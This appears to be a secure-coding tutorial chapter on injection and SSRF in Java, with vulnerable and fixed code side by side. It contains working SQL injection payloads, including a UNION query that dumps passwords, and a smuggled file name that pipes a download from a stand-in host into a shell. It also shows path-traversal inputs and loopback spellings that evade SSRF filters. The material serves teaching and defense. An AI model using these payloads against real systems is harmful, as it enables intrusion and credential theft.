# Injection and SSRF

You escape user input before putting it into HTML, because you know what happens otherwise: XSS. **Injection** is the same family of bug one layer down. Untrusted input becomes **part of a command** that another system interprets: SQL, a shell command, a file path, a template. A related bug, **server-side request forgery** (SSRF), turns a harmless "fetch this URL" feature into a way to reach things the attacker should never see.

Both are still among the most common serious flaws, and both have well-understood fixes.

## SQL injection

When a query is built by pasting strings together, the input can change the query's *structure*, not just its values. Here's a login check and a product search written that way, against the `security` database from [authentication and authorization](info:authn-authz):

```java
import java.sql.*;
import java.util.ArrayList;
import java.util.List;

public class Injection {
    // VULNERABLE: user input pasted into the SQL text
    static String loginConcat(Connection db, String name, String pw) throws SQLException {
        String sql = "SELECT name, is_admin FROM users WHERE name = '" + name + "' AND pw = '" + pw + "'";
        try (Statement st = db.createStatement(); ResultSet rs = st.executeQuery(sql)) {
            return rs.next() ? rs.getString(1) + " (admin=" + rs.getBoolean(2) + ")" : "no match";
        }
    }

    // SAFE: the SQL text is fixed; values travel separately
    static String loginParams(Connection db, String name, String pw) throws SQLException {
        try (var st = db.prepareStatement("SELECT name, is_admin FROM users WHERE name = ? AND pw = ?")) {
            st.setString(1, name);
            st.setString(2, pw);
            try (ResultSet rs = st.executeQuery()) {
                return rs.next() ? rs.getString(1) + " (admin=" + rs.getBoolean(2) + ")" : "no match";
            }
        }
    }

    static List<String> searchConcat(Connection db, String term) throws SQLException {
        String sql = "SELECT title FROM products WHERE title ILIKE '%" + term + "%'";
        var out = new ArrayList<String>();
        try (Statement st = db.createStatement(); ResultSet rs = st.executeQuery(sql)) {
            while (rs.next()) out.add(rs.getString(1));
        }
        return out;
    }

    public static void main(String[] args) throws Exception {
        String url = System.getenv().getOrDefault("DB_URL", "jdbc:postgresql://localhost:5432/security");
        try (Connection db = DriverManager.getConnection(url, "postgres", System.getenv("PGPASSWORD"))) {
            try (Statement st = db.createStatement()) {
                st.execute("DROP TABLE IF EXISTS users, products");
                st.execute("CREATE TABLE users (name text PRIMARY KEY, pw text, is_admin boolean)");
                st.execute("INSERT INTO users VALUES ('root', 'h4rd', true), ('alice', 's3cret', false)");
                st.execute("CREATE TABLE products (title text)");
                st.execute("INSERT INTO products VALUES ('Oak side table'), ('Oak shelf')");
            }
            System.out.println("concat, name = root' --      : " + loginConcat(db, "root' --", "anything"));
            System.out.println("concat, pw = ' OR '1'='1     : " + loginConcat(db, "alice", "' OR '1'='1"));
            System.out.println("params, name = root' --      : " + loginParams(db, "root' --", "anything"));
            System.out.println("params, pw = ' OR '1'='1     : " + loginParams(db, "alice", "' OR '1'='1"));
            System.out.println("search 'oak'                 : " + searchConcat(db, "oak"));
            System.out.println("search with UNION            : "
                    + searchConcat(db, "zzz' UNION SELECT name || ':' || pw FROM users --"));
        }
    }
}
```

```bash
java -cp 'lib/*' Injection.java
```

```
concat, name = root' --      : root (admin=true)
concat, pw = ' OR '1'='1     : root (admin=true)
params, name = root' --      : no match
params, pw = ' OR '1'='1     : no match
search 'oak'                 : [Oak side table, Oak shelf]
search with UNION            : [alice:s3cret, root:h4rd]
```

Three attacks, three different tricks:

- `root' --` closes the string and turns the rest of the query, including the password check, into a comment. Logged in as the admin with any password.
- `' OR '1'='1` makes the query `... WHERE name = 'alice' AND pw = '' OR '1'='1'`. `AND` binds tighter than `OR`, so the condition is true for every row, and the first row happens to be `root`. The attacker typed Alice's name and got the admin.
- The `UNION SELECT` in the search box appends a second query whose rows come back as "search results": every user name and password.

**The fix is parameters, not escaping.** With `PreparedStatement` and `?` placeholders, the database receives the SQL text and the values **separately**; no value can change the structure, whatever characters it contains. That's why the `params` lines find nothing. [SQL from Java](info:sql-from-java) introduced `PreparedStatement`; now you know why it's not optional.

Rules that follow:

- **Always bind values as parameters.** Never build SQL by concatenation, `String.format` or text blocks with user input.
- **Identifiers can't be parameters.** Table names, column names and sort direction in `ORDER BY` must come from an **allow-list** in your code (a task below builds one).
- **ORMs help but aren't magic.** Native queries, string-built JPQL and "raw" escape hatches reintroduce the bug.
- **Least privilege limits the damage.** If the application's database user can't read the `users` table, the UNION attack finds nothing; if it can't `DROP`, the worst injection can't drop.
- **Never store plaintext passwords**, as the example's `pw` column does. Use a slow, salted password hash such as Argon2id, bcrypt or scrypt.

## Other injections

The same mistake in other interpreters:

- **Command injection.** `Runtime.exec("sh -c convert " + fileName)` with a file name like `x.png; curl evil.example | sh`. Use `ProcessBuilder` with an argument **list** and no shell: `new ProcessBuilder("convert", fileName, "out.png")`. Each argument reaches the program as one argument, and `;` is just a character. Validate the input anyway, and watch for arguments starting with `-`, which the program may read as options.
- **Path traversal.** A download endpoint takes a file name, and someone asks for `../../etc/passwd`. Resolve the path, normalize it, and check that it's still inside the directory you meant:

```java
import java.nio.file.Path;

public class Paths {
    static final Path UPLOADS = Path.of("/srv/uploads").toAbsolutePath().normalize();

    static Path safeResolve(String fileName) {
        Path p = UPLOADS.resolve(fileName).normalize();
        if (!p.startsWith(UPLOADS)) throw new IllegalArgumentException("outside uploads: " + fileName);
        return p;
    }

    public static void main(String[] args) {
        for (String name : new String[]{"invoice-42.pdf", "../../etc/passwd", "a/../../uploads-old/x", "/etc/passwd"}) {
            try {
                System.out.println(name + " -> " + safeResolve(name));
            } catch (IllegalArgumentException e) {
                System.out.println(name + " -> REFUSED (" + e.getMessage() + ")");
            }
        }
    }
}
```

```
invoice-42.pdf -> /srv/uploads/invoice-42.pdf
../../etc/passwd -> REFUSED (outside uploads: ../../etc/passwd)
a/../../uploads-old/x -> REFUSED (outside uploads: a/../../uploads-old/x)
/etc/passwd -> REFUSED (outside uploads: /etc/passwd)
```

`Path.startsWith` compares whole path elements, so `/srv/uploads-old` doesn't count as inside `/srv/uploads`; a plain `String.startsWith` would get that wrong.

- **Log injection.** A user name containing a newline forges a fake log line. Structured (JSON) logging escapes it.
- **Header injection.** A redirect URL containing `\r\n` adds headers to your response. Validate URLs and let the HTTP library build headers.
- **Deserialization.** Never deserialize untrusted bytes with a format that can instantiate arbitrary classes: Java's built-in serialization (`ObjectInputStream`), or YAML and JSON libraries configured for polymorphic typing. Bind JSON to specific record types instead.

The principle behind all of them: **keep code and data separate; never let data become code.**

## SSRF: your server fetches for the attacker

A feature takes a URL from the user and your **server** fetches it: import an avatar from a URL, a webhook target, a link preview, a PDF renderer, an image proxy. The attacker supplies an address that only your server can reach: `http://127.0.0.1/admin`, an internal service at `http://10.0.4.12/`, or the cloud **metadata service** at `http://169.254.169.254/`, which on many clouds hands out the machine's credentials. Your server becomes their proxy into your network.

Here's a stand-in internal service on `127.0.0.1:9777` that returns fake credentials, a fetcher that fetches anything, and a fetcher that checks:

```java
import com.sun.net.httpserver.HttpServer;

import java.net.*;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.time.Duration;

public class Ssrf {
    static final HttpClient HTTP = HttpClient.newBuilder()
            .connectTimeout(Duration.ofSeconds(2))
            .followRedirects(HttpClient.Redirect.NEVER)      // we follow redirects ourselves, re-checking each hop
            .build();

    // VULNERABLE: fetches whatever the user asks for
    static String fetchVulnerable(String url) {
        try {
            var r = HTTP.send(HttpRequest.newBuilder(URI.create(url)).build(), HttpResponse.BodyHandlers.ofString());
            return r.statusCode() + " " + r.body();
        } catch (Exception e) {
            return "error: " + e.getClass().getSimpleName() + " " + e.getMessage();
        }
    }

    // SAFER: check the scheme, resolve the name, and check every address it resolves to
    static String fetchChecked(String url) {
        try {
            for (int hop = 0; hop < 3; hop++) {
                URI u = URI.create(url);
                if (!"http".equals(u.getScheme()) && !"https".equals(u.getScheme())) return "BLOCKED: scheme";
                if (u.getHost() == null) return "BLOCKED: no host";
                for (InetAddress a : InetAddress.getAllByName(u.getHost())) {
                    if (!isPublic(a)) return "BLOCKED: " + u.getHost() + " -> " + a.getHostAddress();
                }
                var r = HTTP.send(HttpRequest.newBuilder(u).timeout(Duration.ofSeconds(5)).build(),
                        HttpResponse.BodyHandlers.ofString());
                if (r.statusCode() / 100 != 3) return r.statusCode() + " " + r.body();
                url = u.resolve(r.headers().firstValue("Location").orElseThrow()).toString();   // next hop
            }
            return "BLOCKED: too many redirects";
        } catch (Exception e) {
            return "error: " + e.getClass().getSimpleName() + " " + e.getMessage();
        }
    }

    static boolean isPublic(InetAddress a) {
        if (a.isAnyLocalAddress() || a.isLoopbackAddress() || a.isLinkLocalAddress()
                || a.isSiteLocalAddress() || a.isMulticastAddress()) return false;
        byte[] b = a.getAddress();
        if (b.length == 4) {
            int first = b[0] & 0xff, second = b[1] & 0xff;
            if (first == 100 && second >= 64 && second <= 127) return false;   // 100.64.0.0/10, carrier-grade NAT
            if (first == 0) return false;                                       // 0.0.0.0/8
        } else if ((b[0] & 0xfe) == 0xfc) {
            return false;                                                       // fc00::/7, IPv6 unique local
        }
        return true;
    }

    public static void main(String[] args) throws Exception {
        // a stand-in for an internal service, such as a cloud metadata endpoint
        HttpServer internal = HttpServer.create(new InetSocketAddress(InetAddress.getLoopbackAddress(), 9777), 0);
        internal.createContext("/", ex -> {
            byte[] body = "{\"role\":\"prod-admin\",\"secret_key\":\"FAKE-SECRET-123\"}".getBytes();
            ex.sendResponseHeaders(200, body.length);
            ex.getResponseBody().write(body);
            ex.close();
        });
        internal.start();

        String[] urls = {
                "http://127.0.0.1:9777/latest/meta-data",
                "http://localhost:9777/",
                "http://[::ffff:127.0.0.1]:9777/",
                "http://2130706433:9777/",
                "http://0x7f000001:9777/",
                "file:///etc/passwd",
        };
        for (String url : urls) {
            System.out.println(url);
            System.out.println("  vulnerable: " + fetchVulnerable(url));
            System.out.println("  checked:    " + fetchChecked(url));
        }
        internal.stop(0);
    }
}
```

On macOS, a typical run:

```
http://127.0.0.1:9777/latest/meta-data
  vulnerable: 200 {"role":"prod-admin","secret_key":"FAKE-SECRET-123"}
  checked:    BLOCKED: 127.0.0.1 -> 127.0.0.1
http://localhost:9777/
  vulnerable: 200 {"role":"prod-admin","secret_key":"FAKE-SECRET-123"}
  checked:    BLOCKED: localhost -> 127.0.0.1
http://[::ffff:127.0.0.1]:9777/
  vulnerable: 200 {"role":"prod-admin","secret_key":"FAKE-SECRET-123"}
  checked:    BLOCKED: [::ffff:127.0.0.1] -> 127.0.0.1
http://2130706433:9777/
  vulnerable: 200 {"role":"prod-admin","secret_key":"FAKE-SECRET-123"}
  checked:    BLOCKED: 2130706433 -> 127.0.0.1
http://0x7f000001:9777/
  vulnerable: error: ConnectException null
  checked:    error: UnknownHostException 0x7f000001
file:///etc/passwd
  vulnerable: error: IllegalArgumentException invalid URI scheme file
  checked:    BLOCKED: scheme
```

Four different spellings of the same loopback address reached the internal service through the vulnerable fetcher: the name `localhost`, an IPv4-mapped IPv6 address, and `2130706433`, which is 127.0.0.1 written as one decimal number. A filter that looks for the strings `127.0.0.1` or `localhost` misses three of them. Which odd spellings work depends on the operating system's resolver (hex didn't resolve here; on other systems it may), and that's exactly why string checks lose.

The checked fetcher **resolves the name and checks every resulting address**: loopback, private (site-local), link-local (which includes `169.254.169.254`), carrier-grade NAT, unique-local IPv6, multicast and unspecified addresses are refused. It only allows `http` and `https`, and it turns off automatic redirects and follows them itself, checking each hop, because a public server can answer with `302 Location: http://127.0.0.1/...`.

```warn header="Check-then-connect has a gap"
The checked fetcher resolves the name, checks the addresses, and then `HttpClient` resolves the name **again** to connect. An attacker who controls DNS for their domain can answer the first lookup with a public address and the second with `127.0.0.1` (**DNS rebinding**). Closing that gap means connecting to exactly the address you checked, which `HttpClient` doesn't let you do directly, or doing the check somewhere the attacker can't race: an egress proxy that resolves once and connects to what it checked. [Egress control](info:egress-control) builds one.
```

## Defending against SSRF, in layers

1. **Allow-list destinations** where you can: "only `images.partner.example`". A deny-list of bad addresses is always incomplete.
2. **Resolve and check addresses**, IPv4 and IPv6, not strings.
3. **Re-check every redirect**, or don't follow redirects.
4. **Only `http` and `https`.** No `file:`, `gopher:`, `ftp:` or `jar:`.
5. **Network-level egress control**: run fetching code where it *can't* reach internal services or the metadata endpoint at all (a separate network zone, security groups, an egress proxy). This is the strongest layer because it holds even when the code is wrong ([VPCs](info:vpcs) covers the cloud side).
6. **Harden the metadata service**: on AWS, require IMDSv2's session tokens and keep the hop limit at 1, so a request relayed through a container can't reach it.
7. **Don't return raw responses**: check content type and size, cap bytes and time, and return only what the feature needs (a thumbnail, not the body).

## Input handling in general

- **Validate at the boundary** with a schema: type, length, range, format. Reject rather than "fix".
- **Cap sizes**: bodies, uploads, array lengths, nesting depth, query complexity.
- **Canonicalize before checking**: decode, normalize Unicode, resolve paths, *then* validate. Checking first and decoding later is how filters get bypassed.
- **Prefer allow-lists to deny-lists.**
- **Don't trust headers** such as `Host`, `X-Forwarded-For` or `Content-Type` unless your own proxy set them.
- **Uploads**: check the type by content, store outside any web root under random names, and serve them with `Content-Disposition: attachment` and a safe content type.
- **Error messages** shouldn't contain SQL, stack traces or internal hostnames.

## Summary

- Injection happens when input becomes part of a command. Keep code and data separate.
- SQL: bind every value as a parameter; allow-list identifiers like sort columns; give the app's database user least privilege; hash passwords.
- Commands: `ProcessBuilder` with an argument list, never a shell string. Paths: normalize and check containment with `Path.startsWith`.
- SSRF: resolve and check every address, allow only `http`/`https`, re-check each redirect, and put fetchers behind network egress controls that hold even when code is wrong.
- Validate input at the boundary, cap sizes, canonicalize before checking, and prefer allow-lists.
